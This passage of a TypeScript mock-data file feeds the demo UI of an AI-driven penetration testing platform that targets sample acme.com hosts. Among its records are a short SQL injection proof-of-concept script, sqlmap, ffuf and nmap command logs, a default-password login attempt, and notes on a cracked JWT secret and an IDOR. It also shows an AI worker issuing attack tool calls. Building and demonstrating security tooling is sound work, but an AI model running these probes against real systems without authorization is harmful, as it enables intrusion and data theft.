      domain: "www.acme.com",
    },
    {
      key: "a:7",
      kind: "service",
      label: "api.acme.com",
      tested: true,
      in_scope: true,
      asset_id: 7,
      domain: "api.acme.com",
      url: "https://api.acme.com",
      port: 443,
      page_title: "API Gateway",
      status_code: 401,
    },
    {
      key: "a:8",
      kind: "endpoint",
      label: "https://api.acme.com/v1/orders",
      tested: false,
      in_scope: true,
      asset_id: 8,
      url: "https://api.acme.com/v1/orders?id=",
      domain: "api.acme.com",
    },
    {
      key: "a:9",
      kind: "service",
      label: "admin.acme.com",
      tested: false,
      in_scope: true,
      asset_id: 9,
      domain: "admin.acme.com",
      url: "https://admin.acme.com",
      port: 443,
      page_title: "Admin login",
      status_code: 200,
    },
    {
      key: "a:10",
      kind: "ip",
      label: "203.0.113.10",
      tested: true,
      in_scope: true,
      asset_id: 10,
      ip: "203.0.113.10",
      company_id: 1,
    },
  ],
  edges: [
    { src: "a:1", dst: "c:1" },
    { src: "a:2", dst: "a:1" },
    { src: "a:3", dst: "a:1" },
    { src: "a:4", dst: "a:1" },
    { src: "a:5", dst: "a:2" },
    { src: "a:6", dst: "a:5" },
    { src: "a:7", dst: "a:3" },
    { src: "a:8", dst: "a:7" },
    { src: "a:9", dst: "a:4" },
    { src: "a:10", dst: "c:1" },
  ],
};

// ── Intents/facts/findings linked to this task's assets (/tasks/{id}/asset-refs) ──
// Feed board demo: exploration node → its anchored assets. The real backend reads exploration_anchors; the mock returns a few static ones.
const NODE_ASSETS: Record<string, number[]> = {
  fi1: [3],
  fi2: [2, 4],
  fi3: [5],
  fiRce: [4],
  fiPriv: [19],
  fiJenkins: [21],
  i1: [2],
  i7: [4],
};

export function nodeAssetsFor(nodeId: string): FindingAsset[] {
  return (NODE_ASSETS[nodeId] ?? []).flatMap((id) => {
    const asset = assets.find((candidate) => candidate.id === id);
    return asset ? [assetRef(id)] : [];
  });
}

export function assetRefsFor(_assetId: number) {
  return {
    intents: [
      { id: 12, kind: "intent", state: "done", summary: "SQL injection probing on the www.acme.com search endpoint" },
      {
        id: 18,
        kind: "intent",
        state: "running",
        summary: "Enumerate object-level broken access control (IDOR) on api.acme.com",
      },
    ],
    facts: [
      {
        id: 34,
        kind: "fact",
        state: "confirmed",
        summary: "The search?q= parameter is injectable; the error echoes a MySQL syntax error",
      },
    ],
    findings: [{ id: 41, kind: "finding", state: "confirmed", summary: "[High] SQL injection www.acme.com/search?q=" }],
  };
}

// ── Workspace file manager (/workspace/*, demo: static sample tree) ──
const WS_TREE: Record<string, { name: string; dir: boolean; size: number; content?: string }[]> = {
  "": [
    { name: "t-001", dir: true, size: 0 },
    { name: "transcripts", dir: true, size: 0 },
    {
      name: "notes.md",
      dir: false,
      size: 96,
      content:
        "# Workspace notes\n\n(demo) This is a sample file at the workspace root; it can be edited and saved online.\n",
    },
  ],
  "t-001": [
    { name: "i12", dir: true, size: 0 },
    { name: "recon.txt", dir: false, size: 64, content: "acme.com\nwww.acme.com\napi.acme.com\nadmin.acme.com\n" },
  ],
  "t-001/i12": [
    {
      name: "exploit.py",
      dir: false,
      size: 220,
      content:
        "#!/usr/bin/env python3\n# (demo) SQLi PoC — www.acme.com/search?q=\nimport requests\n\nr = requests.get('https://www.acme.com/search', params={'q': \"1' OR '1'='1\"})\nprint(r.status_code, len(r.text))\n",
    },
    {
      name: "response.html",
      dir: false,
      size: 180,
      content: "<!-- (demo) captured response body fragment -->\n<html><body>MySQL error near ''1'='1'</body></html>\n",
    },
  ],
  transcripts: [
    {
      name: "exp1-worker-i12.jsonl",
      dir: false,
      size: 512,
      content: "(demo) Sample raw LLM conversation log, omitted here.",
    },
  ],
};

const wsClean = (p: string) => p.replace(/^\/+|\/+$/g, "");

export function workspaceList(path: string) {
  const key = wsClean(path);
  const items = WS_TREE[key] ?? [];
  const now = Date.parse("2026-08-09T03:00:00Z");
  return {
    path: key,
    entries: items.map((it, i) => ({
      name: it.name,
      path: key ? `${key}/${it.name}` : it.name,
      dir: it.dir,
      size: it.size,
      mtime: now - i * 3_600_000,
    })),
  };
}

export function workspaceRead(path: string) {
  const key = wsClean(path);
  const slash = key.lastIndexOf("/");
  const parent = slash >= 0 ? key.slice(0, slash) : "";
  const name = slash >= 0 ? key.slice(slash + 1) : key;
  const f = (WS_TREE[parent] ?? []).find((x) => x.name === name && !x.dir);
  return { path: key, size: f?.size ?? 0, binary: false, content: f?.content ?? "" };
}

// ── Tool execution history (/commands) ──
export const commandRecords = [
  {
    id: 1,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "curl -s 'https://www.acme.com/search?q=test'" }),
    output: "HTTP/1.1 200 OK\nContent-Length: 12034\n<html>… search results page …</html>",
    is_error: false,
    created_at: T("2026-08-09T02:10:00Z"),
  },
  {
    id: 2,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "sqlmap -u 'https://www.acme.com/search?q=1' --batch --dbs" }),
    output: "[*] available databases [2]:\n[*] acme_prod\n[*] information_schema\nback-end DBMS: MySQL >= 5.7",
    is_error: false,
    created_at: T("2026-08-09T02:12:30Z"),
  },
  {
    id: 3,
    exploration_id: 1,
    worker: "worker-2",
    tool: "bash",
    command: JSON.stringify({ command: "ffuf -u https://api.acme.com/FUZZ -w common.txt -mc 200,401,403" }),
    output: "v1       [Status: 200]\nhealth   [Status: 200]\norders   [Status: 401]\nadmin    [Status: 403]",
    is_error: false,
    created_at: T("2026-08-09T02:15:00Z"),
  },
  {
    id: 4,
    exploration_id: 1,
    worker: "worker-2",
    tool: "bash",
    command: JSON.stringify({ command: "nmap -sV -p- 203.0.113.10" }),
    output: "PORT    STATE SERVICE VERSION\n22/tcp  open  ssh     OpenSSH 8.9\n443/tcp open  https   nginx 1.24",
    is_error: false,
    created_at: T("2026-08-09T02:18:00Z"),
  },
  {
    id: 5,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "curl -s https://admin.acme.com/login --data 'user=admin&pass=admin123'" }),
    output: "curl: (28) Operation timed out after 10000 ms",
    is_error: true,
    created_at: T("2026-08-09T02:20:00Z"),
  },
];

// ── LLM recordings (/llm/records, /llm/records/{id}) ──
export const llmRecords = [
  {
    id: 1,
    ts: T("2026-08-09T02:10:02Z"),
    model: "claude-opus-4-8",
    profile_name: "Default",
    session_id: "exp1-worker-i12",
    task_id: "t-001",
    worker: "worker-1",
    latency_ms: 3210,
    input_tokens: 8421,
    output_tokens: 512,
    cache_read: 6000,
    cache_write: 1200,
    status: "ok",
  },
  {
    id: 2,
    ts: T("2026-08-09T02:11:40Z"),
    model: "claude-opus-4-8",
    profile_name: "Default",
    session_id: "exp1-planner",
    task_id: "t-001",
    worker: "planner",
    latency_ms: 4180,
    input_tokens: 12044,
    output_tokens: 733,
    cache_read: 9000,
    cache_write: 1500,
    status: "ok",
  },
  {
    id: 3,
    ts: T("2026-08-09T02:15:20Z"),
    model: "claude-opus-4-8",
    profile_name: "Default",
    session_id: "exp1-worker-i18",
    task_id: "t-001",
    worker: "worker-2",
    latency_ms: 2890,
    input_tokens: 7311,
    output_tokens: 421,
    cache_read: 5200,
    cache_write: 900,
    status: "ok",
  },
  {
    id: 4,
    ts: T("2026-08-09T02:16:05Z"),
    model: "claude-opus-4-8",
    profile_name: "Default",
    session_id: "exp1-worker-i18",
    task_id: "t-001",
    worker: "worker-2",
    latency_ms: 900,
    input_tokens: 7600,
    output_tokens: 0,
    cache_read: 5200,
    cache_write: 0,
    status: "error",
    error: "429 Too Many Requests (backed off and retried)",
  },
];

// Distinct tasks with counts, derived from llmRecords above (task picker).
const llmTaskCounts: Record<string, number> = {};
for (const r of llmRecords) if (r.task_id) llmTaskCounts[r.task_id] = (llmTaskCounts[r.task_id] ?? 0) + 1;
export const llmTasks: LLMTask[] = Object.entries(llmTaskCounts).map(([task_id, count]) => ({ task_id, count }));

export function llmRecordDetail(id: number, records = llmRecords) {
  const item = records.find((r) => r.id === id) ?? records[0];
  return {
    ...item,
    request_body: JSON.stringify(
      {
        model: item.model,
        system: "You are the 'worker' of an authorized penetration testing system… (omitted)",
        messages: [
          {
            role: "user",
            content:
              "Begin executing this intent from the system prompt: do only it, produce only facts, and stop when done.",
          },
        ],
        tools: ["bash", "insert_assets", "record_fact", "report_finding"],
      },
      null,
      2,
    ),
    response_body: JSON.stringify(
      {
        stop_reason: item.status === "error" ? "error" : "tool_use",
        content: [
          { type: "text", text: "Probe search?q= for injection; verify with an error-based payload first." },
          { type: "tool_use", name: "bash", input: { command: "curl -s 'https://www.acme.com/search?q=1%27'" } },
        ],
        usage: { input_tokens: item.input_tokens, output_tokens: item.output_tokens },
      },
      null,
      2,
    ),
    // Raw HTTP: the request includes the full tool schema dropped by the normalized view; the response is raw SSE frames.
    raw_request: JSON.stringify({
      model: item.model,
      max_tokens: 8192,
      stream: true,
      system: [
        {
          type: "text",
          text: "You are the 'worker' of an authorized penetration testing system… (omitted)",
          cache_control: { type: "ephemeral" },
        },
      ],
      messages: [
        {
          role: "user",
          content:
            "Begin executing this intent from the system prompt: do only it, produce only facts, and stop when done.",
        },
      ],
      tools: [
        {
          name: "bash",
          description: "Run a single shell command in the target environment and return its output.",
          input_schema: { type: "object", properties: { command: { type: "string" } }, required: ["command"] },
        },
      ],
      thinking: { type: "enabled" },
    }),
    raw_response: [
      `event: message_start`,
      `data: {"type":"message_start","message":{"id":"msg_01mock","model":"${item.model}","usage":{"input_tokens":${item.input_tokens},"output_tokens":1}}}`,
      ``,
      `event: content_block_delta`,
      `data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"Probe search?q= for injection."}}`,
      ``,
      `event: content_block_start`,
      `data: {"type":"content_block_start","index":1,"content_block":{"type":"tool_use","id":"toolu_01mock","name":"bash"}}`,
      ``,
      `event: content_block_delta`,
      `data: {"type":"content_block_delta","index":1,"delta":{"type":"input_json_delta","partial_json":"{\\"command\\":\\"curl -s 'https://www.acme.com/search?q=1%27'\\"}"}}`,
      ``,
      `event: message_delta`,
      `data: {"type":"message_delta","delta":{"stop_reason":"tool_use"},"usage":{"output_tokens":${item.output_tokens}}}`,
      ``,
      `event: message_stop`,
      `data: {"type":"message_stop"}`,
      ``,
    ].join("\n"),
  };
}

// ── Admin users & permissions (/auth/me, /admin/users*) ──────────────────────
const MOCK_ALL_PERMISSIONS = [
  "tasks:run",
  "chat:use",
  "findings:manage",
  "assets:manage",
  "workspace:write",
  "traffic:view",
  "logs:view",
  "models:manage",
  "agents:manage",
  "guardrails:manage",
  "settings:manage",
  "users:manage",
];

export const authMe: AuthMe = {
  username: "Sentry",
  role: "owner",
  enabled: true,
  permissions: [...MOCK_ALL_PERMISSIONS],
  llm_profile_id: null,
  max_concurrent_tasks: 0,
  workspace_root: "/",
};

export const adminUsers: AdminUser[] = [
  {
    username: "Sentry",
    role: "owner",
    enabled: true,
    permissions: [...MOCK_ALL_PERMISSIONS],
    llm_profile_id: null,
    max_concurrent_tasks: 0,
    notes: "Primary instance administrator",
    created_at: T("2026-07-10T08:00:00Z"),
    updated_at: T("2026-07-25T11:30:00Z"),
    last_login_at: T("2026-07-26T03:55:00Z"),
    workspace_path: "/",
    workspace_files: 6,
    workspace_bytes: 1072,
    tasks_total: 2,
    tasks_running: 1,
    tasks_paused: 0,
    findings_total: 4,
    conversations_total: 2,
    tokens_total: 1380820,
  },
  {
    username: "analyst",
    role: "user",
    enabled: true,
    permissions: ["tasks:run", "chat:use", "findings:manage", "assets:manage", "workspace:write"],
    llm_profile_id: 2,
    max_concurrent_tasks: 2,
    notes: "External appsec operator",
    created_at: T("2026-07-15T10:20:00Z"),
    updated_at: T("2026-07-24T15:10:00Z"),
    last_login_at: T("2026-07-26T02:18:00Z"),
    workspace_path: "users/analyst",
    workspace_files: 5,
    workspace_bytes: 18720,
    tasks_total: 2,
    tasks_running: 1,
    tasks_paused: 1,
    findings_total: 2,
    conversations_total: 1,
    tokens_total: 945200,
  },
  {
    username: "auditor",
    role: "user",
    enabled: true,
    permissions: ["traffic:view", "logs:view"],
    llm_profile_id: null,
    max_concurrent_tasks: 1,
    notes: "Compliance reviewer, read-only observability",
    created_at: T("2026-07-20T09:00:00Z"),
    updated_at: T("2026-07-20T09:00:00Z"),
    last_login_at: T("2026-07-25T16:45:00Z"),
    workspace_path: "users/auditor",
    workspace_files: 1,
    workspace_bytes: 840,
    tasks_total: 0,
    tasks_running: 0,
    tasks_paused: 0,
    findings_total: 0,
    conversations_total: 0,
    tokens_total: 0,
  },
];

export const adminUserTaskOwnership: Record<string, string> = {
  "t-acme-web": "Sentry",
  "t-vpn-edge": "Sentry",
  "t-acme-api": "analyst",
  "t-shop-pay": "analyst",
};

export const adminUserConversationOwnership: Record<number, string> = {
  1: "Sentry",
  2: "analyst",
  3: "Sentry",
};

const mockWsBaseTime = Date.parse("2026-07-26T03:30:00Z");

export interface MockWorkspaceNode {
  name: string;
  dir: boolean;
  size: number;
  mtime: number;
  content?: string;
  binary?: boolean;
  too_large?: boolean;
}

const sentryWorkspaceTree: Record<string, MockWorkspaceNode[]> = Object.fromEntries(
  Object.entries(WS_TREE).map(([dir, items]) => [
    dir,
    items.map((it, idx) => ({
      name: it.name,
      dir: it.dir,
      size: it.size,
      mtime: mockWsBaseTime - idx * 3_600_000,
      content: it.content,
    })),
  ]),
);

export const adminUserWorkspaceTrees: Record<string, Record<string, MockWorkspaceNode[]>> = {
  Sentry: sentryWorkspaceTree,
  analyst: {
    "": [
      { name: "tasks", dir: true, size: 0, mtime: mockWsBaseTime - 900_000 },
      { name: "scans", dir: true, size: 0, mtime: mockWsBaseTime - 1_800_000 },
      {
        name: "notes.txt",
        dir: false,
        size: 312,
        mtime: mockWsBaseTime - 600_000,
        content:
          "Engagement notes — api.acme.com\n- Confirmed IDOR on GET /v1/orders?id=1002\n- JWT HS256 secret cracked offline ('secret')\n- Next: verify rate limits on /v1/users/me\n",
      },
      {
        name: "scope-notes.md",
        dir: false,
        size: 428,
        mtime: mockWsBaseTime - 3_600_000,
        content:
          "# Scope notes\n\n- Authorized targets: `api.acme.com`, `shop.acme.com`\n- Exclude payment gateway webhooks\n- Window: Mon–Fri 08:00–20:00 UTC\n",
      },
    ],
    tasks: [{ name: "t-acme-api", dir: true, size: 0, mtime: mockWsBaseTime - 900_000 }],
    "tasks/t-acme-api": [
      {
        name: "report.md",
        dir: false,
        size: 620,
        mtime: mockWsBaseTime - 900_000,
        content:
          "# API Assessment Summary (t-acme-api)\n\n## High\n1. **IDOR** on `/v1/orders?id=` returns other users' order records.\n2. **Weak JWT secret** allows forging arbitrary user claims.\n\n## Low\n- Stack trace disclosure on HTTP 500 responses.\n",
      },
      {
        name: "notes.txt",
        dir: false,
        size: 245,
        mtime: mockWsBaseTime - 1_200_000,
        content:
          "t-acme-api scratchpad\nBaseline order: id=1001 (user 42)\nUnauthorized read: id=1002 (user 77)\n",
      },
    ],
    scans: [
      {
        name: "ffuf-api.json",
        dir: false,
        size: 384,
        mtime: mockWsBaseTime - 2_400_000,
        content:
          '{\n  "command": "ffuf -u https://api.acme.com/FUZZ -w common.txt",\n  "results": [\n    { "input": "v1/orders", "status": 200 },\n    { "input": "v1/users/me", "status": 200 },\n    { "input": "admin", "status": 403 }\n  ]\n}\n',
      },
    ],
  },
  auditor: {
    "": [
      { name: "reports", dir: true, size: 0, mtime: mockWsBaseTime - 10_800_000 },
      {
        name: "review-checklist.md",
        dir: false,
        size: 280,
        mtime: mockWsBaseTime - 14_400_000,
        content:
          "# Compliance Review Checklist\n\n- [x] Verify traffic capture retention window\n- [x] Inspect admin audit log entries\n- [ ] Export high-severity findings summary\n",
      },
    ],
    reports: [
      {
        name: "compliance-summary.txt",
        dir: false,
        size: 196,
        mtime: mockWsBaseTime - 10_800_000,
        content: "Q3 audit snapshot: 3 accounts active, 0 unauthorized privilege changes.\n",
      },
    ],
  },
};

export const adminUserWorkspaces: Record<string, WorkspaceEntry[]> = Object.fromEntries(
  Object.entries(adminUserWorkspaceTrees).map(([username, tree]) => [
    username,
    (tree[""] ?? []).map((n) => ({
      name: n.name,
      path: n.name,
      dir: n.dir,
      size: n.size,
      mtime: n.mtime,
    })),
  ]),
);

export const adminAuditLogs: AdminAuditLog[] = [
  {
    id: 6,
    actor: "Sentry",
    action: "user.task_control",
    target: "analyst",
    detail: { task_id: "t-shop-pay", action: "pause" },
    ip: "127.0.0.1",
    created_at: T("2026-07-26T03:12:00Z"),
  },
  {
    id: 5,
    actor: "Sentry",
    action: "user.revoke_sessions",
    target: "analyst",
    detail: { token_version: 2 },
    ip: "127.0.0.1",
    created_at: T("2026-07-25T19:40:00Z"),
  },
  {
    id: 4,
    actor: "Sentry",
    action: "user.update",
    target: "analyst",
    detail: { max_concurrent_tasks: 2, llm_profile_id: 2 },
    ip: "10.0.0.14",
    created_at: T("2026-07-24T15:10:00Z"),
  },
  {
    id: 3,
    actor: "Sentry",
    action: "user.password_reset",
    target: "auditor",
    detail: { sessions_revoked: true },
    ip: "10.0.0.14",
    created_at: T("2026-07-22T11:05:00Z"),
  },
  {
    id: 2,
    actor: "Sentry",
    action: "user.create",
    target: "auditor",
    detail: { role: "user", permissions: 2 },
    ip: "127.0.0.1",
    created_at: T("2026-07-20T09:00:00Z"),
  },
  {
    id: 1,
    actor: "Sentry",
    action: "user.create",
    target: "analyst",
    detail: { role: "user", permissions: 5 },
    ip: "127.0.0.1",
    created_at: T("2026-07-15T10:20:00Z"),
  },
];

// ── Structured finding metadata, coverage ledger, threat models & test objects ──
export const mockFindingMetadataById: Record<
  string,
  Pick<
    Finding,
    | "cvss_vector"
    | "cvss_score"
    | "cwe"
    | "cve"
    | "confidence"
    | "confidence_rationale"
    | "counterevidence"
    | "remediation"
    | "assumptions"
    | "poc_script"
  >
> = {
  "f-1": {
    cvss_vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:L",
    cvss_score: 9.4,
    cwe: "CWE-89",
    confidence: "high",
    counterevidence: "Verified parameterized baseline query returns 200 with empty list; error only triggers on unescaped parameter.",
    remediation: "Replace string concatenation with bound SQL parameters and disable verbose database error responses.",
    assumptions: "Public search endpoint reachable without authentication.",
    poc_script: "# Baseline vs modified parameter verification\ncurl -sS 'https://portal.acme.com/search?q=baseline'",
  },
  "f-2": {
    cvss_vector: "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
    cvss_score: 6.5,
    cwe: "CWE-639",
    confidence: "high",
    counterevidence: "Confirmed order 1002 belongs to a distinct tenant account and is not marked public or shared.",
    remediation: "Enforce tenant and owner scoping (`WHERE id = $1 AND user_id = $2`) in the order lookup handler.",
    assumptions: "Authenticated standard user session.",
  },
  "f-12": {
    cvss_vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
    cvss_score: 9.8,
    cwe: "CWE-502",
    confidence: "high",
    counterevidence: "Verified safe JSON payload parses normally while untrusted polymorphic type handling accepts arbitrary classes.",
    remediation: "Upgrade parser library, disable polymorphic autoType globally, and restrict deserialization to an explicit allowlist.",
  },
  "f-15": {
    cvss_vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
    cvss_score: 9.8,
    cwe: "CWE-306",
    confidence: "high",
    counterevidence: "Verified unauthenticated access from fresh session without cookies or VPN headers.",
    remediation: "Require SSO authentication and restrict administrative console access to internal management networks.",
  },
};

export const taskCoverageLedgers: Record<string, TaskCoverageLedger> = {
  "t-acme-web": {
    entries: [
      {
        id: 1,
        task_id: 1,
        surface: "/api/v1/orders/{id}",
        risk_area: "Broken Object Level Authorization (BOLA)",
        outcome: "reported",
        evidence: "Verified cross-user order read via f-2 with registered test objects user-a / user-b.",
        worker: "work#1",
        history: [],
        created_at: T("2026-07-25T14:10:00Z"),
        updated_at: T("2026-07-25T14:22:00Z"),
      },
      {
        id: 2,
        task_id: 1,
        surface: "/api/auth/login",
        risk_area: "JWT Algorithm Confusion",
        outcome: "ruled_out",
        evidence: "Server enforces HS256 allowlist in auth middleware and rejects alg=none / RS256 tokens with HTTP 401.",
        worker: "work#2",
        history: [
          {
            outcome: "needs_follow_up",
            evidence: "Initial token decoded; signature enforcement check pending.",
            worker: "work#2",
            updated_at: T("2026-07-25T12:00:00Z"),
          },
        ],
        created_at: T("2026-07-25T12:00:00Z"),
        updated_at: T("2026-07-25T13:15:00Z"),
      },
      {
        id: 3,
        task_id: 1,
        surface: "/api/v1/profile",
        risk_area: "Mass Assignment",
        outcome: "no_issue_found",
        evidence: "Extra role and tenant_id fields ignored; response and subsequent GET unchanged.",
        worker: "work#3",
        history: [],
        created_at: T("2026-07-25T15:05:00Z"),
        updated_at: T("2026-07-25T15:05:00Z"),
      },
      {
        id: 4,
        task_id: 1,
        surface: "/api/v1/webhooks",
        risk_area: "SSRF / Internal Host Access",
        outcome: "needs_follow_up",
        evidence: "Requires tenant-admin role to register webhook URLs; admin test credentials not yet provisioned.",
        worker: "work#4",
        history: [],
        created_at: T("2026-07-25T16:40:00Z"),
        updated_at: T("2026-07-25T16:40:00Z"),
      },
    ],
    summary: {
      total: 4,
      reported: 1,
      no_issue_found: 1,
      ruled_out: 1,
      not_applicable: 0,
      needs_follow_up: 1,
    },
  },
  "t-acme-api": {
    entries: [
      {
        id: 5,
        task_id: 2,
        surface: "/graphql",
        risk_area: "Introspection & Nested Resolver Auth",
        outcome: "ruled_out",
        evidence: "Introspection disabled in production and node(id) enforces tenant context on nested edges.",
        worker: "work#1",
        history: [],
        created_at: T("2026-07-26T01:30:00Z"),
        updated_at: T("2026-07-26T01:30:00Z"),
      },
    ],
    summary: {
      total: 1,
      reported: 0,
      no_issue_found: 0,
      ruled_out: 1,
      not_applicable: 0,
      needs_follow_up: 0,
    },
  },
};

export const taskThreatModels: Record<string, TaskThreatModel[]> = {
  "t-acme-web": [
    {
      id: 1,
      task_id: 1,
      target_key: "portal.acme.com",
      content_md: [
        "## Overview",
        "Customer portal and order-management API behind an Nginx reverse proxy with PostgreSQL storage.",
        "",
        "## Trust Boundaries",
        "- **Anonymous → Public Web/Search**: Unauthenticated requests reach `/search` and `/api/auth/login`.",
        "- **Standard User → Tenant Data**: Authenticated JWT sessions must remain isolated to their own `user_id`.",
        "- **Operator → Internal Admin**: Management endpoints require elevated admin role claims.",
        "",
        "## Attack Surface",
        "- `/search` (legacy reporting query endpoint)",
        "- `/api/v1/orders/{id}` (object lookup and billing history)",
        "- `/api/v1/webhooks` (outbound event callbacks)",
        "",
        "## Severity Calibration",
        "- Cross-tenant PII or order access: **High** (CVSS >= 7.0).",
        "- Unauthenticated database or RCE access: **Critical** (CVSS >= 9.0).",
      ].join("\n"),
      amendments: [
        {
          author: "work#2",
          note: "Confirmed `/api/auth/login` enforces HS256 allowlist and returns generic 401 messages.",
          created_at: T("2026-07-25T13:20:00Z"),
        },
      ],
      updated_by: "planner",
      created_at: T("2026-07-25T09:10:00Z"),
      updated_at: T("2026-07-25T13:20:00Z"),
    },
  ],
};

export const taskTestObjects: Record<string, TaskTestObject[]> = {
  "t-acme-web": [
    {
      id: 1,
      task_id: 1,
      identifier: "sentry-test-user-a@acme.test",
      kind: "account",
      source: "agent",
      details: { role: "standard", order_id: 1001 },
      worker: "work#1",
      created_at: T("2026-07-25T11:30:00Z"),
    },
    {
      id: 2,
      task_id: 1,
      identifier: "order-1001",
      kind: "resource",
      source: "agent",
      details: { owner: "sentry-test-user-a@acme.test" },
      worker: "work#1",
      created_at: T("2026-07-25T11:35:00Z"),
    },
  ],
};
